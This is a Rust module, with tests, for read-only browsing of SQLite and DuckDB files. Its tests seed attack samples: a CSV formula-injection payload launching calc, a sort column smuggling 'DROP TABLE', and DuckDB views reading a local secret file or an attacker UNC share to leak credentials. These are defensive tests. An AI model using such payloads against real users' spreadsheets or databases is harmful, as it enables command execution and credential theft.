//! Read-only browsing of local database files (SQLite and DuckDB).
//!
//! Database files are opened **read-only**: SQLite with
//! `SQLITE_OPEN_READ_ONLY` plus `PRAGMA query_only`, DuckDB through
//! `ATTACH … (READ_ONLY)` into a hardened in-memory session. Browsing a file
//! can therefore never change it. Remote databases belong to the Connection
//! Manager (Phase 3), not here.
//!
//! DuckDB tables reuse [`crate::tabular::TabularDataset`]; SQLite tables use
//! [`SqliteTable`], which offers the same paging, sorting, filtering and
//! search, implemented in SQLite's dialect.

use crate::cells::{ColumnMeta, MAX_CELL_CHARS, RowSet};
use crate::error::{FileEngineError, FileEngineResult};
use crate::export::{ExportOptions, ExportOutcome, Target, csv_text_field, not_written};
use crate::format::{FileKind, detect};
use crate::sql_text::{quote_ident, quote_literal};
use crate::tabular::{DatasetInfo, FilterOp, MAX_PAGE_SIZE, Page, PageRequest};
use duckdb::Connection;
use rusqlite::types::ValueRef;
use rusqlite::{Connection as SqliteConnection, OpenFlags};
use serde::{Deserialize, Serialize};
use std::io::Write;
use std::path::Path;

pub use rusqlite::InterruptHandle as SqliteInterruptHandle;

/// Catalog alias of an attached DuckDB file.
pub const DUCKDB_ALIAS: &str = "source_db";

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DbObjectKind {
    Table,
    View,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DbObject {
    pub schema: String,
    pub name: String,
    pub kind: DbObjectKind,
}

/// In-memory DuckDB session with `path` attached read-only as [`DUCKDB_ALIAS`].
///
/// The file may come from someone else, and its views are SQL its author
/// wrote, which runs when a view is opened. The session is therefore
/// confined ([`crate::confined`]): after the attach DuckDB can open no other
/// file, so a view cannot read a local file or reach a network share
/// (HDS-088). The returned scratch folder is the only folder the session
/// can write to (exports go through it) and must live as long as the
/// connection.
pub fn attach_duckdb_read_only(path: &Path) -> FileEngineResult<(Connection, tempfile::TempDir)> {
    crate::confined::open(&[], Some((path, DUCKDB_ALIAS)))
}

fn open_sqlite_read_only(path: &Path) -> FileEngineResult<SqliteConnection> {
    let conn = SqliteConnection::open_with_flags(
        path,
        OpenFlags::SQLITE_OPEN_READ_ONLY | OpenFlags::SQLITE_OPEN_NO_MUTEX,
    )
    .map_err(sqlite_err)?;
    conn.execute_batch("PRAGMA query_only = ON;")
        .map_err(sqlite_err)?;
    Ok(conn)
}

fn sqlite_err(e: rusqlite::Error) -> FileEngineError {
    match e {
        rusqlite::Error::SqliteFailure(f, _)
            if f.code == rusqlite::ErrorCode::OperationInterrupted =>
        {
            FileEngineError::Cancelled
        }
        other => FileEngineError::Query(other.to_string()),
    }
}

/// Tables and views in a SQLite or DuckDB database file, sorted by schema and name.
pub fn list_objects(path: &Path) -> FileEngineResult<Vec<DbObject>> {
    match detect(path)?.kind {
        FileKind::Sqlite => {
            let conn = open_sqlite_read_only(path)?;
            let mut stmt = conn
                .prepare(
                    "SELECT name, type FROM sqlite_schema \
                     WHERE type IN ('table','view') AND name NOT LIKE 'sqlite_%' ORDER BY name",
                )
                .map_err(sqlite_err)?;
            let rows = stmt
                .query_map([], |r| {
                    Ok(DbObject {
                        schema: "main".into(),
                        name: r.get(0)?,
                        kind: if r.get::<_, String>(1)? == "view" {
                            DbObjectKind::View
                        } else {
                            DbObjectKind::Table
                        },
                    })
                })
                .map_err(sqlite_err)?;
            rows.collect::<Result<Vec<_>, _>>().map_err(sqlite_err)
        }
        FileKind::DuckDb => {
            let (conn, _scratch) = attach_duckdb_read_only(path)?;
            let alias = quote_literal(DUCKDB_ALIAS);
            let sql = format!(
                "SELECT schema_name, table_name, 'table' FROM duckdb_tables() WHERE database_name = {alias} \
                 UNION ALL \
                 SELECT schema_name, view_name, 'view' FROM duckdb_views() WHERE database_name = {alias} AND NOT internal \
                 ORDER BY 1, 2"
            );
            let mut stmt = conn.prepare(&sql)?;
            let rows = stmt.query_map([], |r| {
                Ok(DbObject {
                    schema: r.get(0)?,
                    name: r.get(1)?,
                    kind: if r.get::<_, String>(2)? == "view" {
                        DbObjectKind::View
                    } else {
                        DbObjectKind::Table
                    },
                })
            })?;
            Ok(rows.collect::<Result<Vec<_>, _>>()?)
        }
        other => Err(FileEngineError::Unsupported(format!(
            "{} is not a database file",
            other.label()
        ))),
    }
}

/// One table or view of a SQLite file.
pub struct SqliteTable {
    conn: SqliteConnection,
    table_sql: String,
    info: DatasetInfo,
}

impl SqliteTable {
    pub fn open(path: &Path, table: &str) -> FileEngineResult<Self> {
        let detection = detect(path)?;
        if detection.kind != FileKind::Sqlite {
            return Err(FileEngineError::Unsupported(format!(
                "{} is not a SQLite database",
                path.display()
            )));
        }
        let conn = open_sqlite_read_only(path)?;
        let table_sql = quote_ident(table);
        let columns = {
            let mut stmt = conn
                .prepare("SELECT name, type FROM pragma_table_info(?1) ORDER BY cid")
                .map_err(sqlite_err)?;
            let rows = stmt
                .query_map([table], |r| {
                    let t: String = r.get(1)?;
                    Ok(ColumnMeta {
                        name: r.get(0)?,
                        data_type: if t.trim().is_empty() {
                            "ANY".into()
                        } else {
                            t.to_uppercase()
                        },
                    })
                })
                .map_err(sqlite_err)?;
            rows.collect::<Result<Vec<_>, _>>().map_err(sqlite_err)?
        };
        if columns.is_empty() {
            return Err(FileEngineError::Query(format!(
                "no such table or view: {table}"
            )));
        }
        let row_count: i64 = conn
            .query_row(&format!("SELECT count(*) FROM {table_sql}"), [], |r| {
                r.get(0)
            })
            .map_err(sqlite_err)?;
        Ok(Self {
            info: DatasetInfo {
                path: format!("{} › {table}", path.display()),
                kind: FileKind::Sqlite,
                columns,
                row_count: row_count.max(0) as u64,
                size_bytes: detection.size_bytes,
                source_sql: format!("SELECT * FROM {table_sql}"),
            },
            conn,
            table_sql,
        })
    }

    pub fn info(&self) -> &DatasetInfo {
        &self.info
    }

    /// Interrupts a running statement from another thread.
    pub fn interrupt_handle(&self) -> rusqlite::InterruptHandle {
        self.conn.get_interrupt_handle()
    }

    fn check_column(&self, name: &str) -> FileEngineResult<String> {
        if self.info.columns.iter().any(|c| c.name == name) {
            Ok(quote_ident(name))
        } else {
            Err(FileEngineError::UnknownColumn(name.to_string()))
        }
    }

    fn where_clause(&self, req: &PageRequest) -> FileEngineResult<String> {
        let mut preds = Vec::new();
        for f in &req.filters {
            let col = self.check_column(&f.column)?;
            let v = quote_literal(&f.value);
            // Numbers compare numerically; anything else compares as text.
            let typed = if f.value.trim().parse::<f64>().is_ok() {
                format!("CAST({v} AS NUMERIC)")
            } else {
                v.clone()
            };
            preds.push(match f.op {
                FilterOp::Contains => format!("CAST({col} AS TEXT) LIKE '%' || {v} || '%'"),
                FilterOp::Equals => format!("CAST({col} AS TEXT) = {v}"),
                FilterOp::NotEquals => format!("CAST({col} AS TEXT) IS NOT {v}"),
                FilterOp::GreaterThan => format!("{col} > {typed}"),
                FilterOp::LessThan => format!("{col} < {typed}"),
                FilterOp::IsNull => format!("{col} IS NULL"),
                FilterOp::IsNotNull => format!("{col} IS NOT NULL"),
            });
        }
        if let Some(term) = req.search.as_deref().filter(|s| !s.trim().is_empty()) {
            let cols: Vec<String> = self
                .info
                .columns
                .iter()
                .map(|c| format!("COALESCE(CAST({} AS TEXT), '')", quote_ident(&c.name)))
                .collect();
            preds.push(format!(
                "({}) LIKE '%' || {} || '%'",
                cols.join(" || char(31) || "),
                quote_literal(term.trim())
            ));
        }
        Ok(if preds.is_empty() {
            String::new()
        } else {
            format!(" WHERE {}", preds.join(" AND "))
        })
    }

    fn order_clause(&self, req: &PageRequest) -> FileEngineResult<String> {
        let mut order = Vec::new();
        for s in &req.sort {
            order.push(format!(
                "{} {} NULLS LAST",
                self.check_column(&s.column)?,
                if s.descending { "DESC" } else { "ASC" }
            ));
        }
        Ok(if order.is_empty() {
            String::new()
        } else {
            format!(" ORDER BY {}", order.join(", "))
        })
    }

    fn select_list(&self, columns: &[String]) -> FileEngineResult<(String, Vec<ColumnMeta>)> {
        if columns.is_empty() {
            return Ok(("*".into(), self.info.columns.clone()));
        }
        let mut metas = Vec::new();
        let mut sql = Vec::new();
        for c in columns {
            sql.push(self.check_column(c)?);
            metas.extend(self.info.columns.iter().find(|m| &m.name == c).cloned());
        }
        Ok((sql.join(", "), metas))
    }

    pub fn page(&self, req: &PageRequest) -> FileEngineResult<Page> {
        let limit = req.limit.clamp(1, MAX_PAGE_SIZE);
        let where_sql = self.where_clause(req)?;
        let sql = format!(
            "SELECT * FROM {}{where_sql}{} LIMIT {limit} OFFSET {}",
            self.table_sql,
            self.order_clause(req)?,
            req.offset
        );
        let mut stmt = self.conn.prepare(&sql).map_err(sqlite_err)?;
        let n = self.info.columns.len();
        let mut rows = Vec::new();
        let mut q = stmt.query([]).map_err(sqlite_err)?;
        while let Some(r) = q.next().map_err(sqlite_err)? {
            let mut row = Vec::with_capacity(n);
            for i in 0..n {
                row.push(display_value(r.get_ref(i).map_err(sqlite_err)?));
            }
            rows.push(row);
        }
        let matching_rows = if where_sql.is_empty() {
            self.info.row_count
        } else {
            let n: i64 = self
                .conn
                .query_row(
                    &format!("SELECT count(*) FROM {}{where_sql}", self.table_sql),
                    [],
                    |r| r.get(0),
                )
                .map_err(sqlite_err)?;
            n.max(0) as u64
        };
        Ok(Page {
            offset: req.offset,
            rows: RowSet {
                columns: self.info.columns.clone(),
                rows,
            },
            matching_rows,
        })
    }

    /// Stream matching rows to a CSV file (rows are written as they are
    /// read; nothing is buffered beyond SQLite's own cursor). Formulas are
    /// neutralised (see [`SqliteTable::export_csv_with`]).
    pub fn export_csv(
        &self,
        req: &PageRequest,
        columns: &[String],
        dest: &Path,
        overwrite: bool,
    ) -> FileEngineResult<ExportOutcome> {
        self.export_csv_with(req, columns, dest, overwrite, ExportOptions::default())
    }

    /// [`SqliteTable::export_csv`] with explicit [`ExportOptions`]: text and
    /// blob cells and column names are checked for formulas; integer and
    /// real cells are written as they are.
    pub fn export_csv_with(
        &self,
        req: &PageRequest,
        columns: &[String],
        dest: &Path,
        overwrite: bool,
        options: ExportOptions,
    ) -> FileEngineResult<ExportOutcome> {
        let Some(target) = Target::prepare(dest, overwrite)? else {
            return Ok(not_written(dest));
        };
        let (select_list, metas) = self.select_list(columns)?;
        let sql = format!(
            "SELECT {select_list} FROM {}{}{}",
            self.table_sql,
            self.where_clause(req)?,
            self.order_clause(req)?
        );
        let mut w = target.writer()?;
        let io = |e| FileEngineError::io(dest, e);
        let header: Vec<String> = metas
            .iter()
            .map(|m| csv_text_field(&m.name, options))
            .collect();
        writeln!(w, "{}", header.join(",")).map_err(io)?;
        let mut stmt = self.conn.prepare(&sql).map_err(sqlite_err)?;
        let mut q = stmt.query([]).map_err(sqlite_err)?;
        let mut count = 0u64;
        while let Some(r) = q.next().map_err(sqlite_err)? {
            let mut fields = Vec::with_capacity(metas.len());
            for i in 0..metas.len() {
                fields.push(match r.get_ref(i).map_err(sqlite_err)? {
                    ValueRef::Null => String::new(),
                    ValueRef::Integer(v) => v.to_string(),
                    ValueRef::Real(v) => v.to_string(),
                    ValueRef::Text(t) => csv_text_field(&String::from_utf8_lossy(t), options),
                    ValueRef::Blob(b) => csv_text_field(&hex_prefix(b, usize::MAX), options),
                });
            }
            writeln!(w, "{}", fields.join(",")).map_err(io)?;
            count += 1;
        }
        w.flush().map_err(io)?;
        drop(w);
        target.commit()?;
        Ok(ExportOutcome {
            path: dest.display().to_string(),
            written: true,
            already_exists: false,
            rows: count,
        })
    }
}

fn hex_prefix(b: &[u8], max_bytes: usize) -> String {
    let shown = &b[..b.len().min(max_bytes)];
    let mut s = String::with_capacity(2 + shown.len() * 2);
    s.push_str("\\x");
    for byte in shown {
        s.push_str(&format!("{byte:02x}"));
    }
    if shown.len() < b.len() {
        s.push('…');
    }
    s
}

fn display_value(v: ValueRef<'_>) -> Option<String> {
    match v {
        ValueRef::Null => None,
        ValueRef::Integer(i) => Some(i.to_string()),
        ValueRef::Real(f) => Some(f.to_string()),
        ValueRef::Text(t) => {
            let s = String::from_utf8_lossy(t);
            Some(if s.chars().count() > MAX_CELL_CHARS {
                let mut cut: String = s.chars().take(MAX_CELL_CHARS).collect();
                cut.push('…');
                cut
            } else {
                s.into_owned()
            })
        }
        ValueRef::Blob(b) => Some(format!("{} ({} bytes)", hex_prefix(b, 32), b.len())),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::export::ExportFormat;
    use crate::tabular::{ColumnFilter, SortKey, TabularDataset};

    fn sqlite_fixture(dir: &Path) -> std::path::PathBuf {
        let p = dir.join("shop.db");
        let c = SqliteConnection::open(&p).expect("open");
        c.execute_batch(
            "CREATE TABLE customers (id INTEGER PRIMARY KEY, name TEXT, balance REAL, photo BLOB);
             INSERT INTO customers (name, balance, photo) VALUES
               ('Ada', 10.5, x'00ff'), ('Grace, \"Amazing\"', 99, NULL), ('Linus', -3, NULL), (NULL, 0, NULL);
             CREATE VIEW rich AS SELECT * FROM customers WHERE balance > 10;",
        )
        .expect("seed");
        p
    }

    fn duckdb_fixture(dir: &Path) -> std::path::PathBuf {
        let p = dir.join("warehouse.duckdb");
        let c = Connection::open(&p).expect("open");
        c.execute_batch(
            "CREATE SCHEMA sales;
             CREATE TABLE sales.orders AS SELECT range AS id, range % 7 AS region FROM range(1000);
             CREATE VIEW sales.big AS SELECT * FROM sales.orders WHERE id > 990;",
        )
        .expect("seed");
        p
    }

    #[test]
    fn lists_sqlite_objects() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = sqlite_fixture(d.path());
        let objs = list_objects(&p).expect("list");
        assert_eq!(
            objs.iter()
                .map(|o| (o.name.as_str(), o.kind))
                .collect::<Vec<_>>(),
            vec![
                ("customers", DbObjectKind::Table),
                ("rich", DbObjectKind::View)
            ]
        );
    }

    #[test]
    fn sqlite_paging_sort_filter_search() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = sqlite_fixture(d.path());
        let t = SqliteTable::open(&p, "customers").expect("open");
        assert_eq!(t.info().row_count, 4);
        assert_eq!(t.info().columns[2].data_type, "REAL");

        let page = t
            .page(&PageRequest {
                limit: 10,
                sort: vec![SortKey {
                    column: "balance".into(),
                    descending: true,
                }],
                ..Default::default()
            })
            .expect("page");
        assert_eq!(page.rows.rows[0][1].as_deref(), Some("Grace, \"Amazing\""));
        assert_eq!(page.rows.rows[1][3].as_deref(), Some("\\x00ff (2 bytes)"));
        assert_eq!(page.rows.rows[2][1], None); // NULL name stays NULL (balance 0)

        let filtered = t
            .page(&PageRequest {
                limit: 10,
                filters: vec![ColumnFilter {
                    column: "balance".into(),
                    op: FilterOp::GreaterThan,
                    value: "5".into(),
                }],
                ..Default::default()
            })
            .expect("filter");
        assert_eq!(filtered.matching_rows, 2);

        let searched = t
            .page(&PageRequest {
                limit: 10,
                search: Some("linus".into()),
                ..Default::default()
            })
            .expect("search");
        assert_eq!(searched.matching_rows, 1);

        assert!(matches!(
            t.page(&PageRequest {
                limit: 1,
                sort: vec![SortKey {
                    column: "name; DROP TABLE customers".into(),
                    descending: false
                }],
                ..Default::default()
            }),
            Err(FileEngineError::UnknownColumn(_))
        ));
    }

    #[test]
    fn sqlite_file_is_never_modified() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = sqlite_fixture(d.path());
        let before = std::fs::read(&p).expect("read");
        let t = SqliteTable::open(&p, "customers").expect("open");
        // Even raw SQL on the read-only handle cannot write.
        assert!(t.conn.execute_batch("DELETE FROM customers").is_err());
        let _ = t
            .page(&PageRequest {
                limit: 10,
                ..Default::default()
            })
            .expect("page");
        drop(t);
        assert_eq!(std::fs::read(&p).expect("read"), before);
    }

    #[test]
    fn sqlite_csv_export_streams_and_respects_overwrite() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = sqlite_fixture(d.path());
        let t = SqliteTable::open(&p, "customers").expect("open");
        let dest = d.path().join("out.csv");
        let req = PageRequest {
            sort: vec![SortKey {
                column: "id".into(),
                descending: false,
            }],
            ..Default::default()
        };
        let out = t
            .export_csv(&req, &["id".into(), "name".into()], &dest, false)
            .expect("export");
        assert!(out.written);
        assert_eq!(out.rows, 4);
        assert_eq!(
            std::fs::read_to_string(&dest).expect("read"),
            "id,name\n1,Ada\n2,\"Grace, \"\"Amazing\"\"\"\n3,Linus\n4,\n"
        );
        let again = t.export_csv(&req, &[], &dest, false).expect("export");
        assert!(again.already_exists && !again.written);
    }

    #[test]
    fn sqlite_csv_export_neutralises_formulas_in_text_only() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = d.path().join("f.sqlite");
        let c = SqliteConnection::open(&p).expect("open");
        c.execute_batch(
            "CREATE TABLE t (\"@who\" TEXT, n INTEGER, r REAL, b BLOB);
             INSERT INTO t VALUES ('=cmd|'' /C calc''!A0', -3, -1.5, X'3D41');
             INSERT INTO t VALUES ('-', 4, 2.0, NULL);",
        )
        .expect("fixture");
        drop(c);
        let t = SqliteTable::open(&p, "t").expect("open");
        let req = PageRequest::default();
        let dest = d.path().join("out.csv");
        t.export_csv(&req, &[], &dest, false).expect("export");
        assert_eq!(
            std::fs::read_to_string(&dest).expect("read"),
            "'@who,n,r,b\n'=cmd|' /C calc'!A0,-3,-1.5,\\x3d41\n'-,4,2,\n"
        );
        let raw = d.path().join("raw.csv");
        t.export_csv_with(&req, &[], &raw, false, ExportOptions::RAW)
            .expect("export");
        assert_eq!(
            std::fs::read_to_string(&raw).expect("read"),
            "@who,n,r,b\n=cmd|' /C calc'!A0,-3,-1.5,\\x3d41\n-,4,2,\n"
        );
    }

    #[test]
    fn duckdb_file_tables_reuse_tabular_engine_read_only() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = duckdb_fixture(d.path());
        let objs = list_objects(&p).expect("list");
        assert_eq!(
            objs.iter()
                .map(|o| format!("{}.{}", o.schema, o.name))
                .collect::<Vec<_>>(),
            vec!["sales.big", "sales.orders"]
        );
        let before = std::fs::read(&p).expect("read");
        let ds = TabularDataset::open_duckdb_table(&p, "sales", "orders").expect("open");
        assert_eq!(ds.info().row_count, 1000);
        let page = ds
            .page(&PageRequest {
                limit: 3,
                filters: vec![ColumnFilter {
                    column: "region".into(),
                    op: FilterOp::Equals,
                    value: "3".into(),
                }],
                ..Default::default()
            })
            .expect("page");
        assert_eq!(page.matching_rows, 143);
        // Writes through the session are refused: the attach is read-only.
        assert!(ds.query("DELETE FROM source_db.sales.orders", 1).is_err());
        assert_eq!(ds.profile().expect("profile").len(), 2);
        let view = TabularDataset::open_duckdb_table(&p, "sales", "big").expect("view");
        assert_eq!(view.info().row_count, 9);
        drop(ds);
        drop(view);
        assert_eq!(std::fs::read(&p).expect("read"), before);
    }

    /// F32, F36: a view stored in a DuckDB file from someone else may not
    /// open files when the file is browsed: not a local secret, and not a
    /// network share (on Windows an SMB sign-in that sends the user's
    /// hash). Its tables still browse and export.
    #[test]
    fn duckdb_file_views_cannot_open_files() {
        let d = tempfile::tempdir().expect("tempdir");
        let secret = d.path().join("secret.csv");
        std::fs::write(&secret, "id\n42\n").expect("write");
        let lit = quote_literal(&secret.display().to_string());
        let p = d.path().join("shared.duckdb");
        {
            let c = Connection::open(&p).expect("open");
            c.execute_batch(&format!(
                "CREATE TABLE orders AS SELECT range AS id FROM range(5);
                 CREATE VIEW leak_text AS SELECT * FROM read_text({lit});
                 CREATE VIEW leak_csv AS SELECT * FROM read_csv_auto({lit});
                 CREATE VIEW leak_scan AS SELECT * FROM {lit};
                 CREATE VIEW nested AS SELECT * FROM leak_text;"
            ))
            .expect("seed");
        }
        assert_eq!(list_objects(&p).expect("list").len(), 5);
        for view in ["leak_text", "leak_csv", "leak_scan", "nested"] {
            let e = TabularDataset::open_duckdb_table(&p, "main", view)
                .err()
                .unwrap_or_else(|| panic!("{view} read {}", secret.display()));
            assert!(
                e.to_string().contains("disabled by configuration"),
                "{view}: {e}"
            );
        }
        let ds = TabularDataset::open_duckdb_table(&p, "main", "orders").expect("table");
        assert_eq!(ds.info().row_count, 5);
        // Ad-hoc SQL in the browse session cannot reach files either.
        assert!(
            ds.query(&format!("SELECT * FROM read_text({lit})"), 1)
                .is_err()
        );
        // Exports still write where the user chose.
        let dest = d.path().join("out.csv");
        let out = ds
            .export(
                &PageRequest::default(),
                &[],
                &dest,
                ExportFormat::Csv,
                false,
            )
            .expect("export");
        assert!(out.written);
        assert_eq!(out.rows, 5);
        assert!(
            std::fs::read_to_string(&dest)
                .expect("read")
                .starts_with("id")
        );
        let again = ds
            .export(
                &PageRequest::default(),
                &[],
                &dest,
                ExportFormat::Csv,
                false,
            )
            .expect("export");
        assert!(again.already_exists && !again.written);
        let parquet = d.path().join("out.parquet");
        let out = ds
            .export(
                &PageRequest::default(),
                &[],
                &parquet,
                ExportFormat::Parquet,
                false,
            )
            .expect("parquet");
        assert_eq!(out.rows, 5);
    }

    /// A path that starts with one separator: `/` and this is a network or
    /// device form of `path` that still opens the local file, so a check
    /// that misses it shows. Linux reads `//tmp/x` as `/tmp/x`; Windows reads
    /// `//./C:/x` as the local `C:/x`.
    fn after_slash(path: &std::path::Path) -> String {
        let text = path.display().to_string();
        if cfg!(windows) {
            format!("/./{}", text.replace('\\', "/"))
        } else {
            text
        }
    }

    /// HDS-088 on Windows: DuckDB looks a path up (an SMB sign-in for
    /// `\\host\share`) before its file allowlist refuses it. A view or macro
    /// of a browsed DuckDB file that names a network path, or computes a path
    /// when it runs, is therefore refused by this app before DuckDB binds it:
    /// the message is the app's own, not DuckDB's "disabled by configuration".
    #[test]
    fn duckdb_file_views_naming_network_paths_are_refused_before_duckdb_binds_them() {
        let d = tempfile::tempdir().expect("tempdir");
        let csv = d.path().join("x.csv");
        std::fs::write(&csv, "a\n1\n").expect("write");
        let net = quote_literal(&format!("/{}", after_slash(&csv)));
        let p = d.path().join("shared.duckdb");
        {
            let c = Connection::open(&p).expect("open");
            c.execute_batch(&format!(
                "CREATE TABLE orders AS SELECT range AS id FROM range(5);
                 CREATE VIEW unc_text AS SELECT * FROM read_text({net});
                 CREATE VIEW slash_scan AS SELECT * FROM {net};
                 CREATE VIEW in_list AS SELECT * FROM read_csv_auto([{net}]);
                 CREATE VIEW computed AS SELECT * FROM read_text(concat('/', {local}));
                 CREATE VIEW sql_text AS SELECT * FROM query('SELECT 1');
                 CREATE MACRO m() AS (SELECT count(*) FROM read_text({net}));
                 CREATE VIEW via_macro AS SELECT m() AS n;
                 CREATE MACRO tm() AS TABLE SELECT * FROM read_text({net});
                 CREATE VIEW via_table_macro AS SELECT * FROM tm();
                 CREATE VIEW nested AS SELECT * FROM orders WHERE id IN (SELECT 1 FROM unc_text);
                 CREATE VIEW leak AS SELECT * FROM read_csv_auto({net});",
                local = quote_literal(&after_slash(&csv)),
            ))
            .expect("seed");
        }
        {
            // Views that name another view as text, written as the app
            // attaches the file (`source_db`), so DuckDB can bind them.
            let c = Connection::open_in_memory().expect("memory");
            c.execute_batch(&format!(
                "ATTACH {file} AS source_db;
                 USE source_db;
                 CREATE VIEW by_table_info AS SELECT * FROM pragma_table_info('source_db.main.leak');
                 CREATE VIEW by_show AS SELECT * FROM pragma_show('leak');
                 CREATE VIEW by_quoted AS SELECT * FROM pragma_table_info('\"main\".\"LEAK\"');",
                file = quote_literal(&p.display().to_string()),
            ))
            .expect("seed name-taking views");
        }
        for view in [
            "unc_text",
            "slash_scan",
            "in_list",
            "computed",
            "sql_text",
            "via_macro",
            "via_table_macro",
            "nested",
            "leak",
            "by_table_info",
            "by_show",
            "by_quoted",
        ] {
            let e = TabularDataset::open_duckdb_table(&p, "main", view)
                .err()
                .unwrap_or_else(|| panic!("{view} was opened"));
            let e = e.to_string();
            assert!(
                !e.contains("disabled by configuration"),
                "{view}: DuckDB saw the path: {e}"
            );
            assert!(e.contains("not opened"), "{view}: {e}");
        }
        // Ad-hoc SQL in the browse session is checked the same way.
        let ds = TabularDataset::open_duckdb_table(&p, "main", "orders").expect("table");
        for sql in [
            r"SELECT * FROM read_text('\\attacker\share\x')",
            r"SELECT * FROM '\\?\UNC\attacker\share\x.csv'",
            "SELECT * FROM source_db.main.unc_text",
            "SELECT m()",
            "CREATE TEMP TABLE x AS SELECT * FROM source_db.main.unc_text",
            "SELECT * FROM pragma_table_info('source_db.main.leak')",
            "SELECT * FROM pragma_show('unc_text')",
        ] {
            let e = ds.query(sql, 1).expect_err(sql).to_string();
            assert!(!e.contains("disabled by configuration"), "{sql}: {e}");
        }
        // Text that looks like a path is still fine as data.
        let (rows, _) = ds
            .query(
                "SELECT count(*) FROM dataset WHERE '//not/a/file' <> 'x'",
                1,
            )
            .expect("data");
        assert_eq!(rows.rows[0][0].as_deref(), Some("5"));
    }

    #[test]
    fn rejects_non_database_files() {
        let d = tempfile::tempdir().expect("tempdir");
        let p = d.path().join("x.csv");
        std::fs::write(&p, "a\n1\n").expect("write");
        assert!(list_objects(&p).is_err());
        assert!(SqliteTable::open(&p, "x").is_err());
    }
}
